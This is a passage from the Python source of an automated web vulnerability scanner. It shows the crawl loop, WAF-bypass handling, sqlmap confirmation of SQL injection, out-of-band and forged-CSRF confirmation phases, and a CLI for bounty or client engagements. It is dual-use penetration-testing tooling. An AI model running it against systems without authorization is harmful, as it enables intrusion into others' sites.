            sev_icon = VulnerabilityLogger.SEVERITY_ICONS.get(meta['severity'], '⚪')
            print(f"\n  {sev_icon} {vuln_type.upper()} ({len(vuln_results)} found) │ {meta['cwe_id']} │ CVSS {meta['cvss']} {meta['severity']}")
            print(f"  {'─' * 56}")

            for result in vuln_results[:5]:
                bypass_info = f" (via {result['bypass_used']})" if result['bypass_used'] else ""
                conf = result.get('confidence', 75)
                conf_bar = VulnerabilityLogger.confidence_bar(conf)
                status = result.get('response_status', '?')
                length = result.get('response_length', '?')
                fp_indicators = VulnerabilityLogger.detect_false_positive_indicators(
                    status if isinstance(status, int) else 0, result['payload'], vuln_type
                )

                print(f"    📍 {result['endpoint']} → {result['parameter']}{bypass_info}")
                print(f"       Payload:    {result['payload'][:60]}{'...' if len(result['payload']) > 60 else ''}")
                print(f"       Confidence: {conf_bar}  │  Status: {status}  │  Length: {length}")
                if fp_indicators:
                    for fp in fp_indicators:
                        print(f"       ⚠️  {fp}")
                print()

            if len(vuln_results) > 5:
                print(f"    ... and {len(vuln_results) - 5} more (see JSON report)")

            first = vuln_results[0]
            verify_cmd = VulnerabilityLogger.generate_verification_hint(
                vuln_type, first['endpoint'], first['parameter'],
                'GET', first['payload'],
                param_location=first.get('param_location'),
                path_index=first.get('path_index'),
            )
            if verify_cmd:
                print(f"    💡 Verify: {verify_cmd}")

        print(f"\n{'─' * 60}")

    def run(self, discovery_limit=1000, skip_discovery=False, max_runtime=None,
            endpoints_file=None):
        """Run the crawler.

        Args:
            discovery_limit: Max paths for endpoint discovery
            skip_discovery: Skip endpoint discovery phase
            max_runtime: Max scan duration in seconds (default: self.max_runtime).
                A value <= 0 disables the global timeout entirely (unlimited).
            endpoints_file: Optional path to a JSON file of precise endpoints to
                seed and test before crawling (see load_endpoints_file).
        """
        if max_runtime is not None:
            # <= 0 means "no global timeout" (used by --max-time 0 for full-site
            # coverage runs, e.g. against a deliberately-vulnerable range).
            self.max_runtime = float('inf') if max_runtime <= 0 else max_runtime
        self._scan_start_time = time.time()

        # Registra scan all'inizio — scan_id usato da tutti i record_* durante lo
        # scan. Se uno scan_id è già stato iniettato (fusione traceroute+crawler:
        # sessione condivisa, un solo record_scan nell'orchestratore), NON crearne
        # un altro — si riusa quello condiviso.
        if self.learning_db and self.scan_id is None:
            engagement_id = self.learning_db.ensure_engagement(self.engagement)
            self.scan_id = self.learning_db.record_scan(
                tool='crawler',
                target=self.target_url,
                engagement_id=engagement_id,
            )

        _rt = 'unlimited' if self.max_runtime == float('inf') else f'{self.max_runtime}s'
        logger.info(f"Starting crawl of {self.target_url} (max_runtime={_rt})")

        # Issue #125: if the user passed --resume-input (or -R resolved to a
        # file), hydrate visited/queue/results BEFORE we touch the queue or
        # discovery. load_resume_state raises on a config-identity mismatch.
        _resumed = None
        if self.resume_input_path:
            try:
                _resumed = self._load_resume_state()
                if _resumed is not None:
                    if self.verbose:
                        print(f"\n  🔁 Resumed from {self.resume_input_path} "
                              f"— {len(self.visited_urls)} visited, "
                              f"{self.url_queue.qsize()} queued, "
                              f"{_resumed.total_findings} findings")
            except (OSError, ValueError) as e:
                logger.error("resume: could not load state — %s", e)
                raise

        # Register the OOB (interactsh) domain in the background now, so it is
        # ready by the time the first RFI/SSRF parameter is tested (M1).
        self._start_oob_registration()

        # Resolve initial redirects
        if not self.resolve_initial_redirects():
            logger.error("Failed to reach target URL")
            # Issue #79-B: final state must distinguish "target blocked us"
            # (no coverage obtained) from "0 vulnerabilities" (coverage
            # obtained, nothing found). Pre-fix: both looked the same in
            # attack_surface.json → operator couldn't tell them apart.
            _elapsed = time.time() - self._scan_start_time \
                if self._scan_start_time else 0
            self.results['scan_info'] = self.results.get('scan_info', {})
            self.results['scan_info'].update({
                'status': 'UNREACHABLE',
                'unreachable_reason':
                    'initial target URL failed (connection refused / timeout / TLS)',
                'duration_seconds': round(_elapsed, 1),
                'pages_visited': 0,
            })
            print("\n  🚫 Scan aborted: target UNREACHABLE "
                  "(initial request failed — TCP refused, timeout, or TLS error).")
            print("     attack_surface.json will carry status=UNREACHABLE, "
                  "not an empty success.")
            return self.results

        # Seeded endpoints (--endpoints-file): test them FIRST, before the
        # link/JS crawl. These are the precise API endpoints (often JSON-body)
        # the crawler can't reach on its own; auth/session is already set up by
        # construction, so they go straight through the per-parameter engines.
        if endpoints_file:
            self.scan_seeded_endpoints(self.load_endpoints_file(endpoints_file))

        # Start with resolved target URL — but ONLY if we're not resuming
        # (resume already seeded the queue from the saved state).
        if _resumed is None:
            self.url_queue.put((self.target_url, 0))
        
        # Do initial crawl to detect technologies — skipped on resume (we
        # already have the tech snapshot + initial page crawled from the
        # previous run).
        if _resumed is None:
            initial_url, _ = self.url_queue.get()
            self.crawl_page(initial_url, 0)

            # Smart endpoint discovery based on detected technologies
            if not skip_discovery and self.results['technologies']:
                self.discover_hidden_endpoints(max_paths=discovery_limit)
            elif not skip_discovery:
                # If no tech detected yet, do basic discovery
                logger.info("No technologies detected yet, using basic discovery")
                basic_endpoints = ['/robots.txt', '/sitemap.xml', '/.well-known/', '/api/', '/admin/']
                for endpoint in basic_endpoints:
                    self._queue_url(self.target_url + endpoint, 0)

            # === SEED COMMON VULNERABLE ENDPOINTS ===
            self._seed_common_vulnerable_endpoints()

        # Continue crawling from queue
        _progress_interval = 50  # Print progress every N URLs
        _abort_reason = None
        while not self.url_queue.empty() and len(self.visited_urls) < self.max_pages:
            # Global abort checks (timeout, WAF block, error threshold)
            if self._should_abort_scan():
                elapsed = time.time() - self._scan_start_time
                _abort_reason = (
                    f"timeout ({elapsed:.0f}s)" if elapsed > self.max_runtime
                    else f"WAF block ({self._consecutive_blocks} consecutive)"
                    if self._consecutive_blocks >= self._BLOCK_ABORT_THRESHOLD
                    else f"errors ({self._global_error_count} total)"
                )
                logger.warning(f"Scan aborted: {_abort_reason}. "
                               f"Visited {len(self.visited_urls)} pages, "
                               f"{self.url_queue.qsize()} remaining in queue.")
                break

            try:
                url, depth = self.url_queue.get(timeout=30)
            except queue.Empty:
                logger.info("Queue drained, crawl complete")
                break

            # Skip already-visited URLs (dedup at dequeue time)
            normalized_url = self.normalize_url(url)
            if normalized_url in self.visited_urls:
                continue

            if self.verbose:
                print(f"\n📄 Processing from queue: {url} (depth: {depth})")
            self.crawl_page(url, depth)

            # Progress log con tempo trascorso
            current_count = len(self.visited_urls)
            if current_count % _progress_interval == 0 and current_count > 0:
                elapsed = time.time() - self._scan_start_time
                remaining = self.max_runtime - elapsed
                logger.info(f"Progress: {current_count} pages visited, "
                            f"{self.url_queue.qsize()} in queue, "
                            f"{self.performance_monitor.http_requests} HTTP requests, "
                            f"{elapsed:.0f}s elapsed ({remaining:.0f}s remaining)")

            # Small delay between requests (rate_limiter in crawl_page handles main throttling)
            time.sleep(random.uniform(0.1, 0.3))

            # Issue #125: periodic resume checkpoint. The method is a no-op
            # when --resume-output is not configured, and throttled internally
            # by `resume_save_every` so the save cadence doesn't dominate I/O.
            self._save_resume_state()

        # Log abort reason se presente
        if _abort_reason:
            self.results['scan_info'] = self.results.get('scan_info', {})
            self.results['scan_info']['abort_reason'] = _abort_reason
            self.results['scan_info']['was_aborted'] = True

        # Issue #125: final resume checkpoint — forced, so the last state
        # (including an abort reason) always hits disk if resume is enabled.
        self._save_resume_state(force=True)
        
        # Process results
        self.results['endpoints'] = self.endpoints
        
        # Calculate priorities
        for endpoint in self.results['endpoints']:
            endpoint['priority'] = self.calculate_priority(endpoint)
        
        # Sort by priority
        self.results['endpoints'].sort(key=lambda x: x['priority'], reverse=True)
        
        # Remove duplicates
        self.results['javascript_files'] = list(set(self.results['javascript_files']))
        self.results['api_endpoints'] = list(set(self.results['api_endpoints']))
        self.results['emails'] = list(set(self.results['emails']))
        
        # Scan info finale
        elapsed = time.time() - self._scan_start_time if self._scan_start_time else 0
        scan_info = self.results.get('scan_info', {})
        scan_info.update({
            'duration_seconds': round(elapsed, 1),
            'pages_visited': len(self.visited_urls),
            'total_http_requests': self.performance_monitor.http_requests,
            'total_errors': self._global_error_count,
            'total_blocks': self._total_blocks,
            'waf_detected': self._waf_detected,
            # Issue #91: per-(url,param) breaker; expose both the number of
            # tripped keys and the total payloads silently skipped so the
            # scan summary tells the truth about coverage loss.
            'circuit_broken_params': len(self._circuit_broken),
            'circuit_skipped_payloads': sum(self._circuit_skipped_counts.values()),
        })
        # Issue #79-B: explicit final scan status. UNREACHABLE is set by the
        # early-return branch and must survive this merge. ABORTED is set by
        # the WAF-abort branch (abort_reason / was_aborted). Otherwise the
        # run reached completion — COMPLETED (regardless of vuln count).
        if 'status' not in scan_info:
            scan_info['status'] = 'ABORTED' if scan_info.get('was_aborted') \
                else 'COMPLETED'
        self.results['scan_info'] = scan_info

        logger.info(f"Crawl complete. Found {len(self.results['endpoints'])} endpoints "
                     f"in {elapsed:.0f}s ({self._total_blocks} blocks, "
                     f"{self._global_error_count} errors)")

        # ===== POST-SCAN: SQLi CONFIRMATION VIA SQLMAP =====
        # All SQLi findings detected during the crawl are heuristic (pattern-based).
        # Run sqlmap on each unique endpoint+parameter to confirm or discard them.
        self._confirm_sqli_with_sqlmap()

        # ===== POST-SCAN: OUT-OF-BAND (interactsh) CONFIRMATION =====
        # Poll for RFI/SSRF callbacks triggered during the crawl and log any
        # confirmed blind finding. No-op when OOB is unavailable.
        self._finalize_oob()

        # ===== POST-SCAN: CSRF CONFIRMATION (isolated final phase) =====
        # Replay each collected state-changing action WITHOUT its anti-CSRF
        # token and from a cross-site Origin, and confirm only if it still
        # succeeds. Runs last so the forged state-changing requests never
        # perturb the baselines, session or output of the other tests. No-op
        # when the engine is unavailable or no candidate was collected.
        self._finalize_csrf()

        return self.results
    
    def _confirm_sqli_with_sqlmap(self):
        """
        Post-scan SQLi confirmation using sqlmap.

        All SQLi findings from the heuristic scanner are passed through sqlmap
        to eliminate false positives. Only sqlmap-confirmed findings are kept.
        Unique (endpoint, parameter) pairs are tested once and the result is
        applied to all matching entries in vulnerability_test_results.
        """
        sqli_results = [
            r for r in self.results['vulnerability_test_results']
            if r.get('vulnerability_type', '').lower() in ('sqli', 'sql_injection')
        ]

        if not sqli_results:
            return

        # Try to import SqlmapWrapper
        SqlmapWrapper = None
        try:
            try:
                from core.tools import SqlmapWrapper as _SqlmapWrapper
            except ImportError:
                from tools.sqlmap_wrapper import SqlmapWrapper as _SqlmapWrapper
            SqlmapWrapper = _SqlmapWrapper
        except ImportError:
            logger.debug("SqlmapWrapper not importable - skipping SQLi confirmation")

        if SqlmapWrapper is None:
            logger.warning(
                f"sqlmap wrapper unavailable - {len(sqli_results)} SQLi findings are UNCONFIRMED heuristic detections"
            )
            for r in sqli_results:
                r['sqlmap_confirmed'] = None
            return

        try:
            sqlmap = SqlmapWrapper(
                cookies=dict(self.session.cookies),
                verbose=self.verbose,
                timeout=self.sqlmap_timeout,
                level=3,
                risk=2,
                threads=3,
            )
        except Exception as e:
            logger.error(f"Failed to initialize SqlmapWrapper: {e}")
            for r in sqli_results:
                r['sqlmap_confirmed'] = None
            return

        if not sqlmap.is_available():
            logger.warning(
                f"sqlmap not installed - {len(sqli_results)} SQLi findings are UNCONFIRMED. "
                "Install sqlmap to enable automatic confirmation."
            )
            if self.verbose:
                print(f"\n  ⚠️  sqlmap not installed - {len(sqli_results)} SQLi findings are UNCONFIRMED heuristic detections")
                print(f"     Install: pip install sqlmap  or  sudo apt install sqlmap")
            for r in sqli_results:
                r['sqlmap_confirmed'] = None
            return

        # Deduplicate by (endpoint, parameter) and confirm each combo once
        confirmed_combos = set()
        rejected_combos = set()
        seen_combos = set()

        logger.info(
            f"Running sqlmap to confirm {len(sqli_results)} SQLi findings "
            f"(per-scan timeout: {self.sqlmap_timeout}s)..."
        )
        if self.verbose:
            print(
                f"\n🔍 Running sqlmap to confirm {len(sqli_results)} SQLi heuristic findings "
                f"(timeout: {self.sqlmap_timeout}s)..."
            )

        for result in sqli_results:
            combo = (result['endpoint'], result['parameter'])

            if combo in seen_combos:
                # Reuse previous sqlmap result for same endpoint+parameter
                result['sqlmap_confirmed'] = combo in confirmed_combos
                continue

            seen_combos.add(combo)

            try:
                if self.verbose:
                    print(f"  → Testing {result['parameter']} @ {result['endpoint']} ...")

                sqlmap_result = sqlmap.scan(
                    url=result['endpoint'],
                    parameter=result['parameter'],
                    method=result.get('method', 'GET'),
                )

                if sqlmap_result.is_vulnerable:
                    result['sqlmap_confirmed'] = True
                    confirmed_combos.add(combo)
                    if self.verbose:
                        print(f"    ✅ CONFIRMED ({sqlmap_result.technique})")
                elif not getattr(sqlmap_result, 'completed', True):
                    # sqlmap could not run to a verdict (timeout/error): this is
                    # UNKNOWN, not a rejection. Keep the heuristic finding instead
                    # of silently discarding a possibly-real SQLi.
                    result['sqlmap_confirmed'] = None
                    if self.verbose:
                        reason = sqlmap_result.evidence or "did not complete"
                        print(f"    ⚠️  UNKNOWN ({reason}) - kept for manual review")
                else:
                    result['sqlmap_confirmed'] = False
                    rejected_combos.add(combo)
                    if self.verbose:
                        print(f"    ❌ FALSE POSITIVE - removed")

            except Exception as e:
                logger.debug(f"sqlmap error for {combo}: {e}")
                result['sqlmap_confirmed'] = None  # Unknown - keep it

        # Remove entries that sqlmap explicitly rejected (confirmed=False)
        self.results['vulnerability_test_results'] = [
            r for r in self.results['vulnerability_test_results']
            if r.get('vulnerability_type', '').lower() not in ('sqli', 'sql_injection')
            or r.get('sqlmap_confirmed') is not False
        ]

        confirmed_count = len(confirmed_combos)
        rejected_count = len(rejected_combos)
        unknown_count = len(seen_combos) - confirmed_count - rejected_count

        logger.info(
            f"SQLi confirmation: {confirmed_count} confirmed, "
            f"{rejected_count} false positives removed, "
            f"{unknown_count} unknown (sqlmap error/timeout)"
        )
        if self.verbose or rejected_count > 0 or unknown_count > 0:
            print(f"\n  SQLi Confirmation via sqlmap:")
            print(f"    Heuristic detections: {len(sqli_results)}")
            print(f"    Confirmed:            {confirmed_count}")
            print(f"    False positives:      {rejected_count} (removed)")
            if unknown_count:
                print(f"    Unknown (error):      {unknown_count} (kept)")

    def export_results(self, filename='attack_surface.json'):
        """Export results to JSON file in results directory"""
        # Save in results directory
        output_path = os.path.join(self.results_dir, filename)
        with open(output_path, 'w') as f:
            json.dump(self.results, f, indent=2, default=str)
        logger.info(f"Results exported to {output_path}")

        # Aggiorna record con dati finali e avvia update_priors in background
        if self.learning_db and self.scan_id:
            vulns_found = len(self.results.get('vulnerability_test_results', []))
            self.learning_db._update_scan_outcome(
                scan_id=self.scan_id,
                stack_signature=None,  # crawler non fa stack fingerprinting
                outcome_summary={'vulns_found': vulns_found}
            )
            # Wait (bounded) for the learning update so it actually persists
            # before the process exits (L1).
            self.learning_db.update_priors_blocking(
                'crawler', _hash_target(self.target_url)
            )

        return output_path


def resolve_enabled_vuln_types(included, excluded, all_types):
    """Compute the enabled vuln-type set from the selection flags.

    Returns ``None`` (meaning "test everything", the default) when neither an
    inclusion nor an exclusion was given. Otherwise the base set is the
    inclusion set (or all types, if only exclusions were given) minus the
    exclusions. Raises ``ValueError`` if the selection cancels out to nothing.
    """
    included = {t.lower() for t in (included or ())}
    excluded = {t.lower() for t in (excluded or ())}
    if not included and not excluded:
        return None
    base = included if included else {t.lower() for t in all_types}
    enabled = base - excluded
    if not enabled:
        raise ValueError("vulnerability selection leaves nothing to test "
                         "(inclusion and exclusion flags cancel out)")
    return enabled


def main():
    import argparse

    parser = argparse.ArgumentParser(
        description=f'Smart Vulnerability Crawler v{__version__} with Bypass Integration and Behavioral Analysis',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  security-crawler https://target.com --wordlist-base ~/wordlists
  security-crawler https://target.com --wordlist-base ~/wordlists --max-pages 500 --verbose
  security-crawler https://target.com --wordlist-base ~/wordlists --bypass-file bypasses.json
        """
    )
    parser.add_argument('--version', action='version', version=f'security-crawler {__version__}')
    parser.add_argument('target', nargs='?', help='Target URL to crawl')
    parser.add_argument('--depth', type=int, default=3, help='Maximum crawl depth (default: 3)')
    parser.add_argument('--max-pages', type=int, default=1000, help='Maximum pages to crawl (default: 1000)')
    parser.add_argument('--output', default='attack_surface.json', help='Output JSON file')
    parser.add_argument('--wordlist-base',
                        help='Base path for wordlists (required for scanning). Example: /usr/share/wordlists or ~/wordlists')
    parser.add_argument('--discovery-limit', type=int, default=1000, help='Max paths to test')
    parser.add_argument('--max-time', type=int, default=3600,
                        help='Global scan timeout in seconds (default: 3600). '
                             'Use 0 (or a negative value) for no limit / full-site coverage.')
    parser.add_argument('--rps', type=float, default=3.0,
                        help='Requests per second, global cap (default: 3). Raise for robust '
                             'test targets (e.g. 20); keep low for WAF-protected production. '
                             'Use 0 for no throttle (unlimited).')
    parser.add_argument('--workers', type=int, default=5,
                        help='Parallel workers for probes/payloads (default: 5). Overlaps network '
                             'latency up to the --rps cap.')
    parser.add_argument('--skip-discovery', action='store_true', help='Skip wordlist discovery')
    parser.add_argument('--endpoints-file',
                        help='JSON file of precise endpoints to seed and test before '
                             'crawling (supports POST + JSON body). Array (or '
                             '{"endpoints": [...]}) of {url, method, body_type, parameters}.')
    parser.add_argument('--path-scope', action='store_true',
                        help='Crawl only URLs UNDER the start URL\'s path prefix '
                             '(e.g. start /reflected/index.html -> only /reflected/*, '
                             'never the home page or sibling subtrees). Test "from this URL down".')
    parser.add_argument('--bypass-file', help='JSON file with bypasses')
    parser.add_argument('-v', '--verbose', action='store_true', help='Enable verbose output')
    parser.add_argument('--debug', action='store_true',
                        help='Enable debug mode: logs all I/O data, headers, and data flows to debug_*.json')

    # Vulnerability selection. Default (no flag): test ALL types, predicting the
    # likely type per entry point and injecting the matching payloads (unchanged).
    # An inclusion flag (--xss, --ssti, ...) restricts testing to those types
    # only, still only on entry points predicted to be afflicted. -X/--exclude
    # removes a type from the run (repeatable). Inclusion + exclusion combine:
    # the included set minus the excluded one.
    vuln_group = parser.add_argument_group(
        'vulnerability selection',
        'Default tests every type; these narrow it. Testable types: '
        + ', '.join(sorted(SmartCrawler.TESTABLE_VULN_TYPES)))
    for _vt in sorted(SmartCrawler.TESTABLE_VULN_TYPES):
        vuln_group.add_argument(
            f"--{_vt.replace('_', '-')}", dest=f"only_{_vt}", action='store_true',
            help=f"Test ONLY {_vt} (combinable with other inclusion flags)")
    vuln_group.add_argument(
        '-X', '--exclude', action='append', metavar='TYPE',
        choices=sorted(SmartCrawler.TESTABLE_VULN_TYPES),
        help='Exclude a vulnerability type from the run (repeatable), e.g. -X xss')

    # Issue #71: per-request timeout, exposed from the already-wired ctor
    # param. Default 10s preserves behaviour; raise for slow targets
    # (paesi.bergamo.it-class) instead of fighting read-timeout retries
    # that only burn scan budget.
    parser.add_argument(
        '--http-timeout', type=int, default=10, metavar='SEC',
        help='Per-request HTTP timeout in seconds (default: 10). '
             'Raise for slow targets to avoid false circuit-breaker trips.')

    # Issue #103 flag reference: expose --legacy-trusts-reflection on the
    # CLI too (the ctor param was already there) so operators who see the
    # verifier-gated hint can actually re-run with the flag.
    parser.add_argument(
        '--legacy-trusts-reflection', action='store_true',
        help='Opt-out of the Verifier→Legacy gate for debug / FN hunting '
             '(restores pre-5.18.4 behaviour where a reflected-but-inert '
             'payload could still be confirmed by the legacy heuristics).')

    # Issue #124: sqlmap confirmation timeout. Default bumped from 120s → 300s
    # because --level 3 --risk 2 --technique BEUSTQ routinely needs >2min to
    # finish, leaving otherwise-likely SQLi findings as UNKNOWN.
    parser.add_argument(
        '--sqlmap-timeout', type=int, default=300, metavar='SEC',
        help='Per-finding sqlmap confirmation timeout in seconds (default: 300, '
             'min: 30). Raise for slow targets or if many techniques are enabled.')

    # Authentication options
    learning_group = parser.add_argument_group('adaptive learning')
    learning_group.add_argument(
        '--profile',
        choices=['bounty', 'client'],
        default='bounty',
        help="Learning profile for LearningDB weighting. "
             "'bounty' (default): short memory (half-life ~23d), high "
             "cross-target sharing — one-shot programs. "
             "'client': long memory (half-life ~230d), strict per-target "
             "isolation — recurrent engagements on a stable scope.")
    learning_group.add_argument(
        '--engagement',
        default=None,
        help="Local label for this engagement (e.g. 'acme-2026-q4'). "
             "Shown in logs and output JSON only. NEVER mixed into prior "
             "keys or target hashes, so it cannot leak into the shared DB.")

    auth_group = parser.add_argument_group('authentication')
    auth_group.add_argument('--auth-type', choices=['basic', 'bearer', 'cookie', 'form', 'custom_header'],
                           help='Authentication type')
    auth_group.add_argument('--auth-username', help='Username for authentication')
    auth_group.add_argument('--auth-password', help='Password for authentication')
    auth_group.add_argument('--auth-token', help='Bearer token')
    auth_group.add_argument('--auth-login-url', help='Login URL for form auth')
    auth_group.add_argument('--auth-cookies', help='Cookies in format: name1=value1;name2=value2')
    auth_group.add_argument('--auth-headers', help='Headers in format: Header1:Value1;Header2:Value2')
    auth_group.add_argument('--auth-config', help='JSON file with auth configuration')
    
    args = parser.parse_args()

    # Require target for normal operation
    if not args.target:
        parser.error("the following arguments are required: target")

    # ========== VALIDATE WORDLIST-BASE (REQUIRED for scanning) ==========
    if not args.wordlist_base:
        parser.error("the following arguments are required: --wordlist-base")
    wordlist_base = os.path.expanduser(args.wordlist_base)  # Expand ~ if used
    if not os.path.isdir(wordlist_base):
        print(f"\n  ✗ ERROR: Wordlist base path does not exist: {wordlist_base}")
        print(f"    Please specify a valid path with --wordlist-base")
        print(f"    Example: --wordlist-base /usr/share/wordlists")
        print(f"             --wordlist-base ~/SecLists")
        sys.exit(1)

    # Auto-discover ALL subdirectories in wordlist base (not just hardcoded ones)
    found_dirs = [d for d in sorted(os.listdir(wordlist_base))
                  if os.path.isdir(os.path.join(wordlist_base, d)) and not d.startswith('.')]

    if not found_dirs:
        print(f"\n  ⚠ WARNING: No wordlist directories found in {wordlist_base}")
        print(f"    Detection capabilities may be limited.")
        print(f"    Consider installing SecLists: git clone https://github.com/danielmiessler/SecLists.git")
    # NB: the "Wordlist base / Found" summary is printed AFTER crawler
    # construction (below), so the engine → logger → OOB → selection banner
    # stays grouped at the top of the output.

    # Build auth configuration
    # Priority: command line args > JSON file > defaults
    auth_config = None

    # First: load from JSON file if specified
    if args.auth_config:
        try:
            with open(args.auth_config, 'r') as f:
                auth_config = json.load(f)
            print(f"  ✓ Loaded auth config from {args.auth_config}")
        except Exception as e:
            print(f"  ✗ Error loading auth config: {e}")
            sys.exit(1)

    # Second: merge/override with command line options
    if args.auth_type or args.auth_username or args.auth_token or args.auth_cookies:
        if auth_config is None:
            auth_config = {}

        # Command line args take precedence over JSON file
        if args.auth_type:
            auth_config['type'] = args.auth_type
        if args.auth_username:
            auth_config['username'] = args.auth_username
        if args.auth_password:
            auth_config['password'] = args.auth_password
        if args.auth_token:
            auth_config['token'] = args.auth_token
        if args.auth_login_url:
            auth_config['login_url'] = args.auth_login_url
        if args.auth_cookies:
            cookies = {}
            for cookie in args.auth_cookies.split(';'):
                if '=' in cookie:
                    name, value = cookie.split('=', 1)
                    cookies[name.strip()] = value.strip()
            auth_config['cookies'] = cookies
        if args.auth_headers:
            headers = {}
            for header in args.auth_headers.split(';'):
                if ':' in header:
                    name, value = header.split(':', 1)
                    headers[name.strip()] = value.strip()
            auth_config['headers'] = headers

    # Validate auth_config has a type
    if auth_config and 'type' not in auth_config:
        print("  ✗ Error: auth config must have a 'type' field")
        print("    Valid types: basic, bearer, cookie, form, custom_header, oauth2")
        sys.exit(1)
    
    # Initialize bypass manager
    bypass_manager = None
    if args.bypass_file:
        bypass_manager = BypassManager(args.bypass_file)

    # Resolve vulnerability-type selection. No flags -> None (test all,
    # unchanged). Inclusion flags set the base; -X/--exclude subtracts.
    included = {vt for vt in SmartCrawler.TESTABLE_VULN_TYPES
                if getattr(args, f"only_{vt}", False)}
    try:
        enabled_vuln_types = resolve_enabled_vuln_types(
            included, args.exclude, SmartCrawler.TESTABLE_VULN_TYPES)
    except ValueError as e:
        parser.error(str(e))

    # Create crawler instance with auth and debug mode
    crawler = SmartCrawler(
        args.target,
        max_depth=args.depth,
        max_pages=args.max_pages,
        verbose=args.verbose,
        auth_config=auth_config,
        debug_mode=args.debug,
        enabled_vuln_types=enabled_vuln_types,
        path_scope=args.path_scope,
        requests_per_second=args.rps,
        max_workers=args.workers,
        # Issue #71: per-request HTTP timeout, now routed from CLI.
        http_timeout=args.http_timeout,
        # Issue #103: expose the Verifier→Legacy gate opt-out on the CLI.
        legacy_trusts_reflection=getattr(args, 'legacy_trusts_reflection', False),
        # Issue #124: sqlmap confirmation timeout, routed from CLI.
        sqlmap_timeout=getattr(args, 'sqlmap_timeout', 300),
        # Stage 2 of disegno-apprendimento: profile selection + engagement
        # label. Profile tunes _calculate_weight; engagement is local-only.
        learning_profile=getattr(args, 'profile', None),
        engagement=getattr(args, 'engagement', None),
    )
    # ── Scan configuration ── (specchietto, sorgente unica print_scan_config)
    crawler.print_scan_config(rps=args.rps, endpoints_file=args.endpoints_file,
                              wordlist_base=wordlist_base, found_dirs=found_dirs)


    # Set bypass manager
    if bypass_manager:
        crawler.set_bypass_manager(bypass_manager)

    # Set wordlist base path (REQUIRED - already validated above)
    # Auto-discover all subdirectories as wordlist sources
    discovered_paths = {}
    for d in sorted(os.listdir(wordlist_base)):
        full = os.path.join(wordlist_base, d)
        if os.path.isdir(full) and not d.startswith('.'):
            # Use lowercase key for matching, preserve original path
            key = d.lower().replace('-', '_').replace(' ', '_')
            discovered_paths[key] = full
    # Ensure well-known aliases exist for backward compatibility
    alias_map = {
        'payloadsallthethings': 'payloads',
        'seclists': 'seclists',
        'fuzzdb': 'fuzzdb',
    }
    for original, alias in alias_map.items():
        if original in discovered_paths and alias not in discovered_paths:
            discovered_paths[alias] = discovered_paths[original]

    crawler.wordlist_mapper.base_paths = discovered_paths
    crawler.discovery_mapper.base_paths = discovered_paths
    
    # Run crawler
    results = crawler.run(discovery_limit=args.discovery_limit, skip_discovery=args.skip_discovery,
                          max_runtime=args.max_time, endpoints_file=args.endpoints_file)

    # Export results (returns full path in results directory)
    output_path = crawler.export_results(args.output)
    
    # Print summary
    print("\n" + "="*60)
    print("CRAWL SUMMARY")
    print("="*60)
    print(f"Target: {args.target}")
    print(f"Pages crawled: {len(crawler.visited_urls)}")
    print(f"Endpoints found: {len(results['endpoints'])}")
    print(f"Forms found: {len(results['forms'])}")
    print(f"JavaScript files: {len(results['javascript_files'])}")
    print(f"API endpoints: {len(results['api_endpoints'])}")
    print(f"Interesting files: {len(results['interesting_files'])}")
    
    # Behavioral analysis summary
    if results['behavioral_analysis_results']:
        print(f"\n🧪 BEHAVIORAL ANALYSIS: {len(results['behavioral_analysis_results'])} parameters analyzed")
        
        # Count detected behaviors
        behaviors_detected = defaultdict(int)
        for analysis in results['behavioral_analysis_results']:
            for context, result in analysis['results'].items():
                if result.get('detected'):
                    behaviors_detected[context] += 1
        
        if behaviors_detected:
            print("  Behaviors detected:")
            for behavior, count in behaviors_detected.items():
                print(f"    - {behavior}: {count} parameters")
    
    # Vulnerability test results (sorgente unica, riusata anche dalla fusione)
    crawler.print_vulnerabilities(results)

    # Technology summary
    print("\nDETECTED TECHNOLOGIES:")
    for key, value in results['technologies'].items():
        if value and key not in ['headers', 'cookies', 'javascript_libs', 'infrastructure', 'stack']:
            print(f"  {key.capitalize()}: {value}")
    if results['technologies'].get('javascript_libs'):
        print(f"  JS Libraries: {', '.join(results['technologies']['javascript_libs'])}")
    
    # Infrastructure from bypass file
    if results['technologies'].get('stack'):
        print("\nINFRASTRUCTURE STACK (from bypass file):")
        stack = results['technologies']['stack']
        for component, value in stack.items():
            if value:
                print(f"  {component.capitalize()}: {value}")
    
    # Bypass usage summary
    if bypass_manager and bypass_manager.validated_bypasses:
        print(f"\nBYPASSES USED:")
        for bypass in bypass_manager.validated_bypasses:
            print(f"  ✅ {bypass['type']}: {bypass['description']}")
        
        # Count bypass usage in vulnerability results
        bypass_usage = defaultdict(int)
        for result in results['vulnerability_test_results']:
            if result['bypass_used']:
                bypass_usage[result['bypass_used']] += 1
        
        if bypass_usage:
            print(f"\nBYPASS EFFECTIVENESS:")
            for bypass_type, count in bypass_usage.items():
                print(f"  🔧 {bypass_type}: {count} successful tests")
    
    # Top priority endpoints
    print("\nTOP PRIORITY ENDPOINTS:")
    for endpoint in results['endpoints'][:5]:
        print(f"  [{endpoint['priority']}] {endpoint['method']} {endpoint['url']}")
        for param in endpoint.get('parameters', [])[:2]:
            if param.get('predicted_vulns'):
                vulns = ', '.join([v['type'] for v in param['predicted_vulns']])
                print(f"    └─ {param['name']}: {vulns}")
    
    # Save debug log if debug mode was enabled
    if args.debug and crawler.debug_logger:
        debug_file = crawler.debug_logger.save()
        if debug_file:
            print(f"\n🐛 DEBUG LOG saved to: {debug_file}")
            print("   Contains: all HTTP I/O, headers, auth events, data flows")
            print("   Attach this file when reporting bugs")

    print("\n" + "="*60)
    print(f"📂 All results saved to: {crawler.results_dir}")
    print(f"   - {output_path}")
    print(f"   - {crawler.vuln_logger.vuln_file}")
    if args.debug and crawler.debug_logger:
        print(f"   - {crawler.debug_logger.output_file}")
    print("="*60)


if __name__ == "__main__":
    main()